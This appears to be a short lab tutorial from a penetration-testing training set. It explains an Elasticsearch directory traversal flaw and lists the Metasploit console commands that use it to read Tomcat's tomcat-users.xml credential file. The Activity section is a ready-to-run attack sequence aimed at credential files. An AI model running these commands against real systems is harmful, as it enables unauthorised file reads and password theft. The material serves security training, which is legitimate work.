# Elastic search steal files with directory traversal

## Pre requisites
[Metasploit](metasploit)

## Intro
A directory traversal attack allows an attacker to access files outside of a web
servers root directory. In the following attack we exploit a vulnerability in
the elasticsearch service.
Normally we would access json files from elastic search using a http GET 

But if we prepend the path with /../ we can trick the server into traversing up a
directory. In fact we can move up to the very top level of the filesystem by
repeating this several times ../../../../../../../ if we go too far we will
still be at the top level of the filesystem, this gives us a reliable starting
point from which we can specify any file path on the filesystem, for example the
tomcat-users.xml file which typically contains plain text passwords ;)

This works because of the bug in elastic search, and because the system is poorly configured, allowing the elastic search service user to access files it doesn't need access to.

## Activity
(Needs to be url encoded because this is a http directory traversal hack)

    services -S elastic
    search elasticsearch
    use auxillary/scanner/http/elasticsearch_traversal
    info
    set RHOSTS [IP of windows machine]
    set FILEPATH Program%20Files/Apache%20Software%20foundation/tomcat/apache-tomcat-8.0.33/conf/tomcat-users.xml
    exploit
    loot

## Extensions

[Tomcat remote code execution](tomcat-remote-code-ex)
